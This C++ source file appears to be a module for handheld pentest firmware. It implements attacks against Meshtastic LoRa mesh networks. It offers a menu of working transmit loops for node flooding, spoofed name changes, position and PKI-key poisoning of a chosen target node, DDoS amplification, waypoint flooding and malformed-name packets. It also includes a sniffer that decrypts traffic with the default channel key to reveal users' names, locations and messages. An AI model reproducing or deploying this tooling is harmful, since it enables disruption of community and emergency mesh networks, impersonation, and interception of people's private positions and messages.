#if !defined(LITE_VERSION)
#include "MeshPoison.h"
#include "MeshProto.h"
#include "LoRaRF.h"
#include <Arduino.h>
#include <LittleFS.h>
#include <RadioLib.h>
#include <ArduinoJson.h>
#include <core/display.h>
#include <core/mykeyboard.h>
#include <core/utils.h>
#include <globals.h>
#include <vector>

// Reuse the radio objects/pin helpers from LoRaRF.cpp so mesh mode and
// chat mode share the configured SPI bus and radio variant selection.
extern BruceConfigPins bruceConfigPins;

// ============================================================
//  Config (shared /lora_settings.json with the LoRa chat)
// ============================================================
#ifndef DEFAULT_LORA_FREQUENCY
#define DEFAULT_LORA_FREQUENCY "434500000.00"
#endif
#define MESH_PRESET_KEY "Mesh_Preset"

static uint32_t s_attacker_id = 0;      // per-boot fake node id
static bool s_meshUp = false;           // radio currently in mesh config

static volatile bool s_sniffPacket = false;
static void sniffIsr() { s_sniffPacket = true; }

void startMeshReceive();
static bool ensureMeshRadio();

static uint32_t attackerId() {
    if (s_attacker_id == 0) s_attacker_id = mesh_random_node_id();
    return s_attacker_id;
}

static String settingsPath() { return "/lora_settings.json"; }

static bool loadSettings(JsonDocument &doc) {
    File file = LittleFS.open(settingsPath(), "r");
    if (!file) return false;
    DeserializationError err = deserializeJson(doc, file);
    file.close();
    return err == DeserializationError::Ok;
}

static void saveSettings(const JsonDocument &doc) {
    File file = LittleFS.open(settingsPath(), "w");
    if (!file) return;
    serializeJson(doc, file);
    file.close();
}

// Frequency lives in the chat config (Hz as string, e.g. "869525000.00")
static float meshFreqMHz() {
    JsonDocument doc;
    if (loadSettings(doc)) {
        double band = doc["LoRa_Frequency"].as<String>().toDouble();
        if (band > 1000) band = band / 1000000.0;
        if (band > 0) return (float)band;
    }
    return 869.525f; // Meshtastic EU_868 default slot
}

static uint8_t meshPresetIdx() {
    JsonDocument doc;
    if (loadSettings(doc)) {
        long v = doc[MESH_PRESET_KEY] | (long)MESH_PRESET_LONGFAST;
        if (v >= 0 && v < MESH_NUM_PRESETS) return (uint8_t)v;
    }
    return MESH_PRESET_LONGFAST;
}

static void meshSavePresetIdx(uint8_t idx) {
    JsonDocument doc;
    loadSettings(doc);
    doc[MESH_PRESET_KEY] = idx;
    saveSettings(doc);
}

// ============================================================
//  Radio - Meshtastic modem params (unlike the chat's SF9/BW31k)
// ============================================================
static bool meshRadioInit() {
    const int irqPin = getLoraIrqPin();
    if (getLoraCsPin() == GPIO_NUM_NC || bruceConfigPins.LoRa_bus.mosi == GPIO_NUM_NC ||
        bruceConfigPins.LoRa_bus.miso == GPIO_NUM_NC || bruceConfigPins.LoRa_bus.sck == GPIO_NUM_NC) {
        displayError("LoRa pins not configured!", true);
        return false;
    }
    if (irqPin == GPIO_NUM_NC) {
        displayError("LoRa IRQ pin not configured!", true);
        return false;
    }
    if (!prepareBoardLoRaRadio()) {
        displayError("LoRa Init Failed", true);
        return false;
    }

    const float freqMHz = meshFreqMHz();
    const uint8_t presetIdx = meshPresetIdx();
    const MeshPreset &preset = MESH_PRESETS[presetIdx];

    loraSpi = selectLoraSPIBus();
    clearLoraRadio();

    const bool isSx1262 = (loraRadioVariant == LoRaRadioVariant::SX1262);
    const int busyPin = isSx1262 ? getLoraBusyPin() : GPIO_NUM_NC;
    loraModule = new Module(getLoraCsPin(), irqPin, getLoraResetPin(), busyPin, *loraSpi);

    int state = RADIOLIB_ERR_NONE;
    if (isSx1262) {
        lora1262 = new SX1262(loraModule);
        // sync word 0x2B = Meshtastic private network (SX126x)
        state = lora1262->begin(freqMHz, preset.bwKHz, preset.sf, preset.cr, 0x2B, 22, 16, 1.6f, false);
        if (state == RADIOLIB_ERR_NONE) state = lora1262->setDio2AsRfSwitch(true);
        if (state == RADIOLIB_ERR_NONE) state = lora1262->setCurrentLimit(140);
        if (state == RADIOLIB_ERR_NONE) state = lora1262->setCRC(2);
        if (state == RADIOLIB_ERR_NONE) lora1262->setDio1Action(sniffIsr);
    } else {
        lora1276 = new SX1276(loraModule);
        // sync word 0x12 = Meshtastic private network (SX127x)
        state = lora1276->begin(freqMHz, preset.bwKHz, preset.sf, preset.cr, 0x12, 17, 16);
        if (state == RADIOLIB_ERR_NONE) state = lora1276->setCRC(2);
        if (state == RADIOLIB_ERR_NONE) lora1276->setDio0Action(sniffIsr, CHANGE);
    }

    if (state != RADIOLIB_ERR_NONE) {
        Serial.printf("[MeshPoison] radio init failed (%.3f MHz, %s, err %d)\n",
                      freqMHz, preset.name, state);
        displayError("Mesh radio err " + String(state), true);
        clearLoraRadio();
        return false;
    }

    s_meshUp = true;
    startMeshReceive(); // park in RX
    return true;
}

static bool ensureMeshRadio() {
    if (s_meshUp && (lora1262 || lora1276)) return true;
    return meshRadioInit();
}

void startMeshReceive() {
    if (!s_meshUp) return;
    s_sniffPacket = false;
    if (loraRadioVariant == LoRaRadioVariant::SX1262 && lora1262) lora1262->startReceive();
    else if (lora1276) lora1276->startReceive();
}

static bool meshTx(const MeshTxPacket &pkt) {
    if (!pkt.valid || !s_meshUp) return false;
    int state = RADIOLIB_ERR_NONE;
    if (loraRadioVariant == LoRaRadioVariant::SX1262 && lora1262) {
        state = lora1262->transmit(const_cast<uint8_t *>(pkt.data), pkt.len);
    } else if (lora1276) {
        state = lora1276->transmit(const_cast<uint8_t *>(pkt.data), pkt.len);
    } else {
        return false;
    }
    startMeshReceive();
    if (state != RADIOLIB_ERR_NONE) {
        Serial.printf("[MeshPoison] TX failed: %d\n", state);
        return false;
    }
    return true;
}

// ============================================================
//  UI helpers
// ============================================================
static void meshHeader(const char *title) {
    tft.fillScreen(TFT_BLACK);
    tft.setTextColor(bruceConfig.priColor, TFT_BLACK);
    tft.setTextSize(FM);
    tft.setCursor(BORDER_PAD_X, BORDER_PAD_Y);
    tft.print(title);
}

static void attackProgress(const char *name, uint32_t sent, uint32_t total) {
    tft.fillRect(0, tftHeight / 2 - 30, tftWidth, 60, TFT_BLACK);
    tft.setTextColor(bruceConfig.priColor, TFT_BLACK);
    tft.setTextSize(FM);
    tft.drawCentreString(name, tftWidth / 2, tftHeight / 2 - 26);
    char buf[40];
    snprintf(buf, sizeof(buf), "%lu / %lu", (unsigned long)sent, (unsigned long)total);
    tft.setTextColor(TFT_WHITE, TFT_BLACK);
    tft.drawCentreString(buf, tftWidth / 2, tftHeight / 2 - 4);
    tft.setTextColor(bruceConfig.secColor, TFT_BLACK);
    tft.drawCentreString("ESC to stop", tftWidth / 2, tftHeight / 2 + 16);
}

static uint32_t askCount(const char *title, uint32_t def) {
    char buf[16];
    snprintf(buf, sizeof(buf), "%lu", (unsigned long)def);
    String s = num_keyboard(buf, 10, title);
    if (s == "\x1B" || s.isEmpty()) return 0;
    uint32_t v = (uint32_t)strtoul(s.c_str(), nullptr, 10);
    return v ? v : def;
}

static uint32_t askNodeId(const char *title) {
    String s = hex_keyboard("", 8, title);
    if (s == "\x1B" || s.isEmpty()) return 0;
    while (s.startsWith("!")) s.remove(0, 1);
    uint32_t id = (uint32_t)strtoul(s.c_str(), nullptr, 16);
    if (id == 0 || id == 0xFFFFFFFFUL) {
        displayError("Invalid node id");
        return 0;
    }
    return id;
}

static bool askLatLon(float &lat, float &lon) {
    String s = num_keyboard("41.387400", 12, "Latitude");
    if (s == "\x1B") return false;
    lat = atof(s.c_str());
    if (lat < -85 || lat > 85) { displayError("Invalid latitude"); return false; }
    s = num_keyboard("2.168600", 12, "Longitude");
    if (s == "\x1B") return false;
    lon = atof(s.c_str());
    if (lon < -180 || lon > 180) { displayError("Invalid longitude"); return false; }
    return true;
}

// Ask count, then loop building+TX until count or ESC
static void runAttackLoop(
    const char *name, uint32_t count, uint32_t interPktMs,
    const std::function<MeshTxPacket()> &build
) {
    if (!ensureMeshRadio()) return;
    meshHeader(name);
    uint32_t sent = 0;
    for (uint32_t i = 0; i < count; i++) {
        if (check(EscPress)) break;
        MeshTxPacket pkt = build();
        if (pkt.valid && meshTx(pkt)) sent++;
        attackProgress(name, sent, count);
        if (i + 1 < count) delay(interPktMs);
    }
    char buf[48];
    snprintf(buf, sizeof(buf), "%lu pkts sent", (unsigned long)sent);
    displaySuccess(buf, true);
}

// ============================================================
//  Attacks
// ============================================================
static void attackFlood() {
    uint32_t count = askCount("Node count:", 50);
    if (!count) return;
    uint8_t ch = mesh_channel_hash(meshPresetIdx());
    runAttackLoop("Node Flood", count, 400, [ch]() {
        return attack_flood_node(attackerId(), ch);
    });
}

static void attackNamechange() {
    uint32_t target = askNodeId("Target node (hex):");
    if (!target) return;
    String lname = keyboard("", 20, "Long name:");
    if (lname == "\x1B" || lname.isEmpty()) return;
    String sname = keyboard("", 4, "Short name:");
    if (sname == "\x1B" || sname.isEmpty()) return;
    uint32_t count = askCount("Repeats:", 3);
    if (!count) return;
    uint8_t ch = mesh_channel_hash(meshPresetIdx());
    runAttackLoop("Name Change", count, 500, [&]() {
        return attack_namechange(attackerId(), target, lname.c_str(), sname.c_str(), ch);
    });
}

static void attackPositionPoison() {
    uint32_t target = askNodeId("Target node (hex):");
    if (!target) return;
    float lat, lon;
    if (!askLatLon(lat, lon)) return;
    uint32_t count = askCount("Repeats:", 3);
    if (!count) return;
    uint8_t ch = mesh_channel_hash(meshPresetIdx());
    runAttackLoop("Position Poison", count, 500, [&]() {
        return attack_position_poison(
            attackerId(), target, lat, lon, 0,
            1735689600UL + millis() / 1000, ch);
    });
}

static void attackPkiPoison() {
    uint32_t target = askNodeId("Target node (hex):");
    if (!target) return;
    String lname = keyboard("", 20, "Long name:");
    if (lname == "\x1B" || lname.isEmpty()) return;
    String sname = keyboard("", 4, "Short name:");
    if (sname == "\x1B" || sname.isEmpty()) return;
    uint32_t count = askCount("Repeats:", 3);
    if (!count) return;
    uint8_t ch = mesh_channel_hash(meshPresetIdx());
    runAttackLoop("PKI Poison", count, 500, [&]() {
        return attack_pki_poison(attackerId(), target, lname.c_str(), sname.c_str(), ch);
    });
}

static void attackDdos() {
    uint32_t count = askCount("Packet count:", 10);
    if (!count) return;
    runAttackLoop("DDoS Amplify", count, 300, []() {
        return attack_ddos_amplification(0);
    });
}

static void attackWaypointFlood() {
    uint32_t count = askCount("Waypoints:", 20);
    if (!count) return;
    uint8_t ch = mesh_channel_hash(meshPresetIdx());
    runAttackLoop("Waypoint Flood", count, 400, [ch]() {
        return attack_waypoint_flood(attackerId(), ch);
    });
}

static void attackMalformedName() {
    uint32_t count = askCount("Packets:", 10);
    if (!count) return;
    uint8_t ch = mesh_channel_hash(meshPresetIdx());
    runAttackLoop("Malformed Name", count, 400, [ch]() {
        return attack_malformed_name(attackerId(), ch);
    });
}

// ============================================================
//  Sniffer - RX promiscuous with default-PSK decrypt
// ============================================================
static const int SNIFF_MAX_LINES = 9;

static void formatSniffLine(
    const uint8_t *pkt, size_t len, int rssi, char *out, size_t cap
) {
    MeshPacketHeader hdr;
    MeshData d;
    const char *portTag = "enc";
    char info[24] = "";

    if (!mesh_parse_header(pkt, len, hdr)) return;
    // pkt payload was already decrypted in place with the default PSK
    if (mesh_parse_data(pkt, len, d)) {
        switch (d.portnum) {
            case PORTNUM_NODEINFO: {
                DiscoveredNode node;
                if (mesh_parse_user(d.payload, d.payload_len, node)) {
                    snprintf(info, sizeof(info), "%s", node.long_name);
                }
                portTag = "USER";
                break;
            }
            case PORTNUM_POSITION: {
                DiscoveredNode node;
                if (mesh_parse_position(d.payload, d.payload_len, node)) {
                    snprintf(info, sizeof(info), "%.4f,%.4f", (double)node.lat, (double)node.lon);
                }
                portTag = "POS";
                break;
            }
            case PORTNUM_TEXT_MESSAGE: {
                size_t n = d.payload_len < sizeof(info) - 1 ? d.payload_len : sizeof(info) - 1;
                memcpy(info, d.payload, n);
                info[n] = '\0';
                portTag = "TXT";
                break;
            }
            case PORTNUM_WAYPOINT: portTag = "WPT"; break;
            default: {
                snprintf(info, sizeof(info), "p%u", (unsigned)d.portnum);
                portTag = "";
                break;
            }
        }
    }

    snprintf(out, cap, "%d %08X %s%s%s", rssi, (unsigned)hdr.from, portTag,
             portTag[0] && info[0] ? " " : "", info);
}

static void meshSniffer() {
    if (!ensureMeshRadio()) return;

    meshHeader("Mesh Sniffer");
    const float freq = meshFreqMHz();
    const uint8_t presetIdx = meshPresetIdx();
    tft.setTextColor(bruceConfig.secColor, TFT_BLACK);
    tft.setTextSize(FP);
    char line[48];
    snprintf(line, sizeof(line), "%.3f MHz  %s", (double)freq, MESH_PRESETS[presetIdx].name);
    tft.drawCentreString(line, tftWidth / 2, 24);

    std::vector<String> lines;
    lines.reserve(SNIFF_MAX_LINES);
    uint32_t total = 0;
    bool dirty = true;

    while (!check(EscPress)) {
        if (s_sniffPacket) {
            s_sniffPacket = false;
            size_t len = 0;
            int state = RADIOLIB_ERR_NONE;
            uint8_t buf[256];

            if (loraRadioVariant == LoRaRadioVariant::SX1262 && lora1262) {
                len = lora1262->getPacketLength(true);
                if (len > sizeof(buf)) len = sizeof(buf);
                state = lora1262->readData(buf, len);
            } else if (lora1276) {
                len = lora1276->getPacketLength(true);
                if (len > sizeof(buf)) len = sizeof(buf);
                state = lora1276->readData(buf, len);
            } else {
                state = -1;
            }
            startMeshReceive();

            if ((state == RADIOLIB_ERR_NONE || state == RADIOLIB_ERR_CRC_MISMATCH) && len > MESH_HEADER_SIZE) {
                MeshPacketHeader hdr;
                mesh_parse_header(buf, len, hdr);
                // decrypt with the default public channel PSK, in place
                mesh_crypt_payload(buf + MESH_HEADER_SIZE, len - MESH_HEADER_SIZE, hdr.id, hdr.from);

                int rssi = (loraRadioVariant == LoRaRadioVariant::SX1262 && lora1262)
                               ? (int)lora1262->getRSSI()
                               : (lora1276 ? (int)lora1276->getRSSI() : 0);

                char out[64];
                formatSniffLine(buf, len, rssi, out, sizeof(out));
                lines.push_back(String(out));
                total++;
                if (lines.size() > SNIFF_MAX_LINES) lines.erase(lines.begin());
                dirty = true;
            }
        }

        if (dirty) {
            int y = 40;
            tft.fillRect(0, y, tftWidth, tftHeight - y, TFT_BLACK);
            tft.setTextSize(FP);
            tft.setTextColor(bruceConfig.priColor, TFT_BLACK);
            for (auto &l : lines) {
                tft.setCursor(BORDER_PAD_X, y);
                tft.print(l);
                y += LH * FP + 2;
            }
            tft.setTextColor(bruceConfig.secColor, TFT_BLACK);
            snprintf(line, sizeof(line), "pkts: %lu", (unsigned long)total);
            tft.drawCentreString(line, tftWidth / 2, tftHeight - LH * FP - 4);
            dirty = false;
        }
        delay(10);
    }
    startMeshReceive(); // leave the radio in RX for the next tool
}

// ============================================================
//  Preset picker
// ============================================================
static void meshPresetMenu() {
    std::vector<Option> options;
    const uint8_t cur = meshPresetIdx();
    for (uint8_t i = 0; i < MESH_NUM_PRESETS; i++) {
        const MeshPreset &p = MESH_PRESETS[i];
        options.push_back({String(p.name) + " (" + String(p.sf, DEC) + "/" + String((int)p.bwKHz) + "k)",
                           [i]() { meshSavePresetIdx(i); }});
    }
    addOptionToMainMenu();
    int sel = loopOptions(options, MENU_TYPE_SUBMENU, "Mesh Preset", cur);
    if (sel >= 0 && sel < (int)MESH_NUM_PRESETS) {
        // re-init with the new preset
        s_meshUp = false;
        clearLoraRadio();
    }
}

// ============================================================
//  Submenu
// ============================================================
void meshtasticPoison() {
    while (true) {
        const float freq = meshFreqMHz();
        String title = "Mesh @" + String(freq, 3);
        String presetLabel = "Preset: " + String(MESH_PRESETS[meshPresetIdx()].name);

        std::vector<Option> options = {
            {"Node Flood",      []() { attackFlood(); }},
            {"Name Change",     []() { attackNamechange(); }},
            {"Position Poison", []() { attackPositionPoison(); }},
            {"PKI Poison",      []() { attackPkiPoison(); }},
            {"DDoS Amplify",    []() { attackDdos(); }},
            {"Waypoint Flood",  []() { attackWaypointFlood(); }},
            {"Malformed Name",  []() { attackMalformedName(); }},
            {"Mesh Sniffer",    []() { meshSniffer(); }},
            {presetLabel,       []() { meshPresetMenu(); }},
        };
        addOptionToMainMenu();
        int sel = loopOptions(options, MENU_TYPE_SUBMENU, title.c_str());
        if (sel == -1 || sel == (int)options.size() - 1) break; // Back / ESC
    }
    // LoRa chat re-inits the radio with its own params on entry
    s_meshUp = false;
}
#endif
